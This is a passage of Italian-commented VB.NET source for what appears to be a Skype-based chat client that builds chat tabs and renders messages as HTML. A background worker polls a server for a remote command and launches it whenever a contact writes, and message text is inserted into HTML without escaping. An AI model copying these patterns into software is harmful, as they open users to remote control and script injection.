                '**************************************************

                ' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
                '***********************************************
                If BWComandiRemoti.IsBusy = False Then

                    'MsgBox("GO_1!")

                    ' AVVIA IL BW
                    '**************
                    BWComandiRemoti.RunWorkerAsync()


                End If



                'MsgBox("mittente: " & Mittente)

                Dim myTabPage = New System.Windows.Forms.TabPage
                Dim myWebBrowser = New System.Windows.Forms.WebBrowser


                myTabPage.Name = Destinatario

                myWebBrowser.Dock = System.Windows.Forms.DockStyle.Fill
                myWebBrowser.ScriptErrorsSuppressed = True
                'myWebBrowser.Anchor = AnchorStyles.Top
                'myWebBrowser.Anchor = AnchorStyles.Left
                'myWebBrowser.Anchor = AnchorStyles.Right
                'myWebBrowser.Anchor = AnchorStyles.Bottom
                myWebBrowser.Name = Destinatario
                myWebBrowser.AllowWebBrowserDrop = False


                ' QUI BLOCCA IL MENU CONTESTUALE DI IE (TASTO DESTRO)
                '*******************************************************
                Try
                    myWebBrowser.IsWebBrowserContextMenuEnabled = False
                Catch ex As Exception
                End Try


                TabControlCryptoChat.TabPages.Add(Destinatario, Destinatario)
                TabControlCryptoChat.TabPages(Destinatario).Controls.Add(myWebBrowser)
                TabControlCryptoChat.SelectedTab = TabControlCryptoChat.TabPages(Destinatario)

                ' il primo giro va bene così (non fa il post back)
                myWebBrowser.DocumentText = Text

                'TabControlCryptoChat.TabPages(Destinatario).ImageIndex = 0
                'My.Computer.Audio.Play(My.Resources.ding, AudioPlayModeAudioPlayMode.Background)
                'My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)


 

            End If


            ' se è l'altro contatto che scrive ...
        Else


            ' VERSIONE 2.0.0.1: GENNAIO 2011
            '**********************************************************************
            '**********************************************************************
            ' NB: TUTTE LE VOLTE CHE SI CREA UNA CHAT QUANDO L'ALTRO CONTATTO MI SCRIVE
            ' CONTROLLA SE ESISTE UN COMANDO SUL SERVER:
            ' MESSO QUI PERCHE' SU RICEZIONE MESSAGGIO TROPPI ACCESSI AL SERVER !!!
            '***********************************************************************
            '
            ' QUI DEVE FAR PARTIRE IL BW CHE CONTROLLA CON WS
            ' SUL SERVER SE ESISTE UN COMANDO "ON": SE ESISTE
            ' LO LANCIA , SE NO ESCE
            ' NB: STESSA COSA DEVE FARLA SULL'AVVIO
            '**************************************************

            ' SE IL BW E' BUSY = FALSE (QUINDI NON ATTIVO)
            '***********************************************
            If BWComandiRemoti.IsBusy = False Then

                'MsgBox("L'ALTRO MI SCRIVE")

                ' AVVIA IL BW
                '**************
                BWComandiRemoti.RunWorkerAsync()


            End If



            Dim myTabPage = New System.Windows.Forms.TabPage
            Dim myWebBrowser = New System.Windows.Forms.WebBrowser


            myTabPage.Name = Mittente

            myWebBrowser.Dock = System.Windows.Forms.DockStyle.Fill
            myWebBrowser.ScriptErrorsSuppressed = True
            myWebBrowser.AllowWebBrowserDrop = False


            ' QUI BLOCCA IL MENU CONTESTUALE DI IE (TASTO DESTRO)
            '*******************************************************
            Try
                myWebBrowser.IsWebBrowserContextMenuEnabled = False
            Catch ex As Exception
            End Try


            myWebBrowser.Name = Mittente

            TabControlCryptoChat.TabPages.Add(Mittente, Mittente)
            TabControlCryptoChat.TabPages(Mittente).Controls.Add(myWebBrowser)
            myWebBrowser.DocumentText = Text




            ' se la scheda NON è già selezionata mette icona nuovo mess
            If TabControlCryptoChat.SelectedTab.Name <> Mittente Then
                TabControlCryptoChat.TabPages(Mittente).ImageIndex = 0
                'My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)
                'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.WaitToComplete)
                'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.Background)
                My.Computer.Audio.Play(My.Resources.boing1, AudioPlayMode.Background)

            End If

            'My.Computer.Audio.PlaySystemSound(Media.SystemSounds.Beep)
            'My.Computer.Audio.Play(My.Resources.ding, AudioPlayMode.Background)



        End If




        ' attiva il tool tip
        ToolTipCloseChat.Active = True

        TimerSendMessageFocus.Start()




    End Sub



    Public Sub AggiungiTesto(ByVal Testo As String, _
    ByVal Mittente As String, _
    ByVal Destinatario As String, _
    ByVal RandomColor As String, _
    ByVal DataOra As Date)



        Dim strMessageOriginal As String = Trim(Testo)
        Dim strMessageLEFT, strMessageLEFThttps, strMessageLEFTtmp1, _
        strMessageLINK, strMessageLINKtmp1, _
        strMessageRIGHT, strMessageRIGHTtmp1 As String

        Dim strHeader As String



        '' VECCHIO TRACCIATO CON MITTENTE E DESTINATARIO (NON SERVE COSI CON TAB)
        ''**********************************************************************
        'strHeader = _
        '"<font size='1' color='#000000' face='Arial'>" & _
        '"<table width='100%' " & _
        '"bgcolor='" & RandomColor & "' border='1' cellpadding='0' cellspacing='0'><tr valign='top'><td><font size='1' color='#000000' face='Arial'><div><b>" & _
        'Mittente & "</b> writes to <b>" & _
        'Destinatario & "</b> at " & _
        'DataOra & "</div></font></td></tr></table>" & _
        '"<table width='100%' border='0' cellpadding='0' cellspacing='0'>" & _
        '"<tr valign='top'><td><font size='1' color='#000000' face='Arial'><b>" '"</div></font></td></tr></table><b>"


        ' PER PROVA
        'Mittente = "<REMOVED: Skype name>"
        'Mittente = "<REMOVED: Skype name>"


        Dim intFusoMittente, intFusoDestinatario As Integer
        Dim OraMittente, FusoMittente, CittaMittente, NazioneMittente As String
        Dim DataOraDestinatarioGTM As Date



        ' ALTRA PROVA:
        '**********************************
        'Dim DataOraMittenteGMT As Date
        'Dim DataOraDestinatarioGMT As Date
        'Dim DataOraMittente As Date
        'Dim DataOraDestinatario As Date
        'Dim FusoMittente As Integer
        'Dim FusoDestinatario As Integer
        'Dim DifferenzaOreTraMittenteEDestinatario As Integer

        'FusoMittente = m_skype.User(Mittente).Timezone
        'FusoDestinatario = m_skype.User(Destinatario).Timezone
 
        'DataOraMittenteGMT = DateAdd(DateInterval.Hour, -FusoMittente, DataOra)
        'DataOraDestinatarioGMT = DateAdd(DateInterval.Hour, -FusoMittente, DataOra)


        'MsgBox(DataOraMittenteGMT)
        'MsgBox(DataOraDestinatarioGMT)


        'DataOraMittente = DataOra
        'DataOraDestinatario = DateAdd(DateInterval.Hour, -FusoMittente + FusoDestinatario, DataOra)


        'MsgBox(DataOraMittente)
        'MsgBox(DataOraDestinatario)


        ' *************************************
        ' FINE ALTRA PROVA




        ' QUI FUSO DEL DESTINATARIO 
        '****************************
        Try


            ' se il numero del fuso è positivo mette il segno negativo
            If m_skype.User(Destinatario).Timezone > 0 Then

                intFusoDestinatario = -m_skype.User(Destinatario).Timezone

            Else
                'se è negativo lo lascia così com'è (se no verrebbe pos)
                intFusoDestinatario = m_skype.User(Destinatario).Timezone

            End If


        Catch ex As Exception

            intFusoDestinatario = 0

        End Try







        ' QUI CODICE PER CALCOLARE L'ORA MITTENTE DAL FUSO (POSITIVO E NEGATIVO)
        '************************************************************************
        Try

            '  
            If m_skype.User(Mittente).Timezone > 0 Then

                intFusoMittente = m_skype.User(Mittente).Timezone

            Else
                'se è negativo lo lascia così com'è (se no verrebbe pos)
                intFusoMittente = m_skype.User(Mittente).Timezone

            End If



            'RECUPERA ORA GTM (GREENWEETCH) DEL DESTINATARIO PER PORTARE
            ' IL FUSO A ZERO
            DataOraDestinatarioGTM = Format(DateAdd(DateInterval.Hour, _
            intFusoDestinatario, DateAdd(DateInterval.Hour, _
            intFusoMittente, DataOra)), "HH:mm")

            ' CALCOLO ORA MITTENTE
            OraMittente = Format(DataOraDestinatarioGTM, "HH:mm")




            ''RECUPERA ORA GTM (GREENWEETCH) DEL DESTINATARIO PER PORTARE
            '' IL FUSO A ZERO
            'DataOraDestinatarioGTM = Format(DateAdd(DateInterval.Hour, _
            'intFusoDestinatario, DataOra), "HH:mm")


            '' CALCOLO ORA MITTENTE
            'OraMittente = Format(DateAdd(DateInterval.Hour, _
            'intFusoMittente, DataOraDestinatarioGTM), "HH:mm")






        Catch ex As Exception
            intFusoMittente = 0
            OraMittente = "?"
        End Try



        ' QUI IL CODICE PER AGGIUNGERE IL + O - DA VISUALIZZARE
        '******************************************************
        If intFusoMittente > 0 Then

            ' SE POS AGGIUNGE +
            FusoMittente = "+" & intFusoMittente
        Else

            ' SE NEGAT LO LASCIA COSI
            FusoMittente = intFusoMittente

        End If





        CittaMittente = m_skype.User(Mittente).City
        NazioneMittente = m_skype.User(Mittente).Country

        If CittaMittente = "" Then CittaMittente = "?"
        If NazioneMittente = "" Then NazioneMittente = "?"


        ' CON FUSO E ORA : DA FINIRE
        '******************************
        'strHeader = _
        '"<font size='1' color='#000000' face='Arial'>" & _
        '"<table width='100%' " & _
        '"bgcolor='" & RandomColor & "' border='1' cellpadding='0' cellspacing='0'><tr valign='top'><td><font size='1' color='#000000' face='Arial'><div><b>" & _
        'Mittente & "</b> [" & _
        'OraMittente & " (" & FusoMittente & "h)," & CittaMittente & "," & NazioneMittente & _
        '"] writes" & _
        '" at " & _
        'Format(DataOra, "dd/MM/yy HH:mm:ss") & "</div></font></td></tr></table>" & _
        '"<table width='100%' border='0' cellpadding='0' cellspacing='0'>" & _
        '"<tr valign='top'><td><font size='1' color='#000000' face='Arial'><b>" '"</div></font></td></tr></table><b>"



        ' CON CITTA E STATO SENZA  ORA
        '**********************************
        strHeader = _
        "<font size='1' color='#000000' face='Arial'>" & _
        "<table width='100%' " & _
        "bgcolor='" & RandomColor & "' border='1' cellpadding='0' cellspacing='0'><tr valign='top'><td><font size='1' color='#000000' face='Arial'><div><b>" & _
        Mittente & "</b> [" & _
        "" & FusoMittente & "h GMT, " & CittaMittente & ", " & NazioneMittente & _
        "] writes" & _
        " at " & _
        Format(DataOra, "dd/MM/yy HH:mm:ss") & "</div></font></td></tr></table>" & _
        "<table width='100%' border='0' cellpadding='0' cellspacing='0'>" & _
        "<tr valign='top'><td><font size='1' color='#000000' face='Arial'><b>" '"</div></font></td></tr></table><b>"



        '' SENZA NIENTE
        ''****************
        'strHeader = _
        '"<font size='1' color='#000000' face='Arial'>" & _
        '"<table width='100%' " & _
        '"bgcolor='" & RandomColor & "' border='1' cellpadding='0' cellspacing='0'><tr valign='top'><td><font size='1' color='#000000' face='Arial'><div><b>" & _
        'Mittente & "</b> writes" & _
        '" at " & _
        'Format(DataOra, "dd/MM/yy HH:mm:ss") & "</div></font></td></tr></table>" & _
        '"<table width='100%' border='0' cellpadding='0' cellspacing='0'>" & _
        '"<tr valign='top'><td><font size='1' color='#000000' face='Arial'><b>" '"</div></font></td></tr></table><b>"






        ' qui il messaggio alla sx del link http:// (con spazio in fondo)
        strMessageLEFT = FROMSxTODx_ReturnSx(strMessageOriginal, "http://")

        ' qui il messaggio alla sx del link https:// (con spazio in fondo)
        strMessageLEFThttps = FROMSxTODx_ReturnSx(strMessageOriginal, "https://")


        ' se sono tutti e 2 nulli vuol dire che non c'è link o inizia per htttp
        ' o https ...
        If (strMessageLEFT = "") And (strMessageLEFThttps = "") Then


            ' se è nullo vuol dire che non c'è link nel messaggio o che inizia
            ' con il link ....
            '*****************************************************
            If strMessageLEFT = "" Then


                If Microsoft.VisualBasic.Left(strMessageOriginal, 7) = "http://" Then


                    Try
                        ' qui recupera la stringa link che inizia con http://
                        strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFT)))

                    Catch ex As Exception

                    End Try


                    ' qui estrapola il link
                    strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")

                    ' se questa var è nulla vuol dire che abbiamo solo il link
                    If strMessageLINK = "" Then


                        Try
                            ' qui recupera la stringa link che inizia con http://
                            strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT)))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>", True)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>")

                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>"


                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText


                    Else


                        Try
                            ' qui il testo che rimane
                            strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLINK))

                        Catch ex As Exception

                        End Try


                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>", True)


                        ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                        '**************************************************
                        strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                        strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & strMessageLEFT & " " & _
                        "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                        strMessageRIGHT & "</b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText



                    End If


                Else

                    ' QUI DEVE VALUTARE HTTPS.....
                    '******************************
                    ' se è nullo vuol dire che non c'è link nel messaggio o che inizia
                    ' con il link ....
                    '*****************************************************
                    If strMessageLEFThttps = "" Then


                        If Microsoft.VisualBasic.Left(strMessageOriginal, 8) = "https://" Then


                            Try
                                ' qui recupera la stringa link che inizia con http://
                                strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                                Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                            Catch ex As Exception

                            End Try

                            ' qui estrapola il link
                            strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")

                            ' se questa var è nulla vuol dire che abbiamo solo il link
                            If strMessageLINK = "" Then


                                Try
                                    ' qui recupera la stringa link che inizia con https://
                                    strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                                    Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                                Catch ex As Exception

                                End Try

                                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>", True)


                                CreaTabChat(Mittente, Destinatario, _
                                strHeader & "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & _
                                strMessageLINK & "</a></b></td></tr></table><br>")


                                '' VERSO IL BASSO
                                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>"

                                ' VERSO L'ALTO
                                'WebBrowser1.DocumentText = _
                                'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & _
                                'strMessageLINK & "</a></b></td></tr></table><br>" & _
                                'WebBrowser1.DocumentText


                            Else

                                Try
                                    ' qui il testo che rimane
                                    strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                                    Len(strMessageOriginal) - Len(strMessageLINK))

                                Catch ex As Exception

                                End Try


                                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>", True)


                                ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                                '**************************************************
                                strMessageLEFThttps = AggiungiEmoticons(strMessageLEFThttps)
                                strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                                CreaTabChat(Mittente, Destinatario, _
                                strHeader & strMessageLEFThttps & " " & _
                                "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                                strMessageRIGHT & "</b></td></tr></table><br>")


                                '' VERSO IL BASSO
                                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>"

                                ' VERSO L'ALTO
                                'WebBrowser1.DocumentText = _
                                'strHeader & strMessageLEFThttps & " " & _
                                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                                'strMessageRIGHT & "</b></td></tr></table><br>" & _
                                'WebBrowser1.DocumentText


                            End If


                        Else

                            'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", strHeader & strMessageOriginal & "</b></td></tr></table><br>", True)


                            ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                            '**************************************************
                            strMessageOriginal = AggiungiEmoticons(strMessageOriginal)


                            CreaTabChat(Mittente, Destinatario, _
                            strHeader & strMessageOriginal & "</b></td></tr></table><br>")


                            '' VERSO IL BASSO
                            'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                            '                           strHeader & strMessageOriginal & "</b></td></tr></table><br>"


                            ' VERSO L'ALTO
                            'WebBrowser1.DocumentText = _
                            'strHeader & strMessageOriginal & "</b></td></tr></table><br>" & _
                            'WebBrowser1.DocumentText



                        End If


                        ' c'è link...
                    Else

                        Try
                            ' qui recupera la stringa link che inizia con http://
                            strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT)))

                        Catch ex As Exception

                        End Try


                        ' qui estrapola il link
                        strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")


                        Try
                            ' qui il testo che rimane
                            strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFT) - 1 - Len(strMessageLINK))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>", True)


                        ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                        '**************************************************
                        strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                        strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & strMessageLEFT & " " & _
                        "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                        strMessageRIGHT & "</b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & strMessageLEFT & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText


                    End If




                End If


                ' c'è link...
            Else

                Try
                    ' qui recupera la stringa link che inizia con http://
                    strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                    Len(strMessageOriginal) - Len(strMessageLEFT)))
                Catch ex As Exception

                End Try


                ' qui estrapola il link
                strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")


                Try
                    ' qui il testo che rimane
                    strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                    Len(strMessageOriginal) - Len(strMessageLEFT) - 1 - Len(strMessageLINK))

                Catch ex As Exception

                End Try

                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>", True)


                ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                '**************************************************
                strMessageLEFT = AggiungiEmoticons(strMessageLEFT)
                strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                CreaTabChat(Mittente, Destinatario, _
                strHeader & strMessageLEFT & " " & _
                "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                strMessageRIGHT & "</b></td></tr></table><br>")


                '' VERSO IL BASSO
                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>"

                ' VERSO L'ALTO
                'WebBrowser1.DocumentText = _
                'strHeader & strMessageLEFT & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>" & _
                'WebBrowser1.DocumentText


            End If




            ' se http è nullo e https non nullo
        ElseIf (strMessageLEFT = "") And (strMessageLEFThttps <> "") Then




            ' QUI DEVE VALUTARE HTTPS.....
            '******************************
            ' se è nullo vuol dire che non c'è link nel messaggio o che inizia
            ' con il link ....
            '*****************************************************
            If strMessageLEFThttps = "" Then


                If Microsoft.VisualBasic.Left(strMessageOriginal, 8) = "https://" Then

                    Try
                        ' qui recupera la stringa link che inizia con http://
                        strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                    Catch ex As Exception

                    End Try

                    ' qui estrapola il link
                    strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")

                    ' se questa var è nulla vuol dire che abbiamo solo il link
                    If strMessageLINK = "" Then

                        Try
                            ' qui recupera la stringa link che inizia con https://
                            strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>", True)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & "<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a></b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText



                    Else

                        Try
                            ' qui il testo che rimane
                            strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                            Len(strMessageOriginal) - Len(strMessageLINK))

                        Catch ex As Exception

                        End Try

                        'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                        'strHeader & strMessageLEFThttps & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>", True)


                        ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                        '**************************************************
                        strMessageLEFThttps = AggiungiEmoticons(strMessageLEFThttps)
                        strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                        CreaTabChat(Mittente, Destinatario, _
                        strHeader & strMessageLEFThttps & " " & _
                        "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                        strMessageRIGHT & "</b></td></tr></table><br>")


                        '' VERSO IL BASSO
                        'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                        'strHeader & strMessageLEFThttps & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>"

                        ' VERSO L'ALTO
                        'WebBrowser1.DocumentText = _
                        'strHeader & strMessageLEFThttps & " " & _
                        '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                        'strMessageRIGHT & "</b></td></tr></table><br>" & _
                        'WebBrowser1.DocumentText


                    End If


                Else

                    'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                    'strHeader & strMessageOriginal & "</b></td></tr></table><br>", True)


                    ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                    '**************************************************
                    strMessageOriginal = AggiungiEmoticons(strMessageOriginal)

                    CreaTabChat(Mittente, Destinatario, _
                    strHeader & strMessageOriginal & "</b></td></tr></table><br>")


                    '' VERSO IL BASSO
                    'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                    'strHeader & strMessageOriginal & "</b></td></tr></table><br>"

                    ' VERSO L'ALTO
                    'WebBrowser1.DocumentText = _
                    'strHeader & strMessageOriginal & "</b></td></tr></table><br>" & _
                    'WebBrowser1.DocumentText


                End If


                ' c'è link...
            Else

                ' estrapola il link con testo se c'è a dx
                strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                ' qui guarda se c'è testo a dx
                strMessageRIGHT = FROMDxTOSx_ReturnDx(strMessageLINKtmp1, " ")

                ' se non ritorna nulla a dx vuol dire che non c'è testo
                If strMessageRIGHT = "" Then


                    Try
                        ' qui recupera la stringa link che inizia con https://
                        strMessageLINK = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                    Catch ex As Exception

                    End Try


                    Try
                        ' qui il testo che rimane
                        strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFThttps) - 1 - Len(strMessageLINK))

                    Catch ex As Exception

                    End Try



                    ' c'è testo a dx
                Else

                    Try
                        ' qui recupera la stringa link che inizia con https://
                        strMessageLINKtmp1 = Trim(Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFThttps)))

                    Catch ex As Exception

                    End Try


                    ' qui estrapola il link
                    strMessageLINK = FROMSxTODx_ReturnSx(strMessageLINKtmp1, " ")


                    Try
                        ' qui il testo che rimane
                        strMessageRIGHT = Microsoft.VisualBasic.Right(strMessageOriginal, _
                        Len(strMessageOriginal) - Len(strMessageLEFThttps) - 1 - Len(strMessageLINK))

                    Catch ex As Exception

                    End Try



                End If


                'My.Computer.FileSystem.WriteAllText(PathApplication & "\Tmp\" & "scc.html", _
                'strHeader & strMessageLEFThttps & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>", True)


                ' LA ROUTINE CHE AGGIUNGE (SE CI SONO LE FACCINE!)
                '**************************************************
                strMessageLEFThttps = AggiungiEmoticons(strMessageLEFThttps)
                strMessageRIGHT = AggiungiEmoticons(strMessageRIGHT)


                CreaTabChat(Mittente, Destinatario, _
                strHeader & strMessageLEFThttps & " " & _
                "<a href=" & Chr(34) & strMessageLINK & Chr(34) & " target='_blank'>" & strMessageLINK & "</a>" & _
                strMessageRIGHT & "</b></td></tr></table><br>")


                '' VERSO IL BASSO
                'WebBrowser1.DocumentText = WebBrowser1.DocumentText & _
                'strHeader & strMessageLEFThttps & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>"

                ' VERSO L'ALTO
                'WebBrowser1.DocumentText = _
                'strHeader & strMessageLEFThttps & " " & _
                '"<a href='" & strMessageLINK & "' target='_blank'>" & strMessageLINK & "</a>" & _
                'strMessageRIGHT & "</b></td></tr></table><br>" & _
                'WebBrowser1.DocumentText


            End If




            ' se http non nullo e https nullo
        ElseIf (strMessageLEFT <> "") And (strMessageLEFThttps = "") Then




            ' se è nullo vuol dire che non c'è link nel messaggio o che inizia
            ' con il link ....
            '*****************************************************
            If strMessageLEFT = "" Then


                If Microsoft.VisualBasic.Left(strMessageOriginal, 7) = "http://" Then

                    Try
                        ' qui recupera la stringa link che inizia con http://
